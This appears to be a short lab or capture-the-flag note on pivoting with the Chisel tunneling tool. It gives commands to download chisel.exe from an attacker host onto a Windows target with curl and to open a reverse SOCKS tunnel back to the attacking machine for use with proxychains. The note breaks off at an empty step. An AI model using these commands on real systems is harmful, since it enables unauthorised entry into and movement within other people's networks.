What is this tool used for?
- Chisel is used for tunneling traffic through a SOCKS proxy for example and allowing for communication inside a network. 


Downloading chisel (Git Clone): 
```bash
git clone https://github.com/jpillora/chisel.git
```

We also need to download the binaries for our target, in this example we will use windows. On the chisel github, go to releases page -> assets -> download windows zip file. 

Once downloaded unzip and now you have the windows binary. 


### Setting up Chisel

1. We need to move the windows binary over to the target machine
	1. Use any method available for data transfer! ie curl, wget, Evil-Winrm
	2. curl http://10.10.14.21:8001/chisel.exe -o chisel.exe
2. Once the binary has been uploaded, we can go back over to our attacking host and run the following commands:
   ```chisel server -p 8001 --reverse --socks5.``` 
   This will start the chisel server and allow for communication with the executable we will run on the target host. 
3. Go back to target machine and run the following: ```.\chisel.exe client <attacking_ip:port> R:socks```. This will now start the communication with your proxy.
4. Editing the /etc/hosts file to now point the hostname to the localhost
	1. 127.0.0.1             <host_name>
5. Now that we have a connection, we can then start running commands using the `proxychains` at the start of each command in order to run the command. 
6. 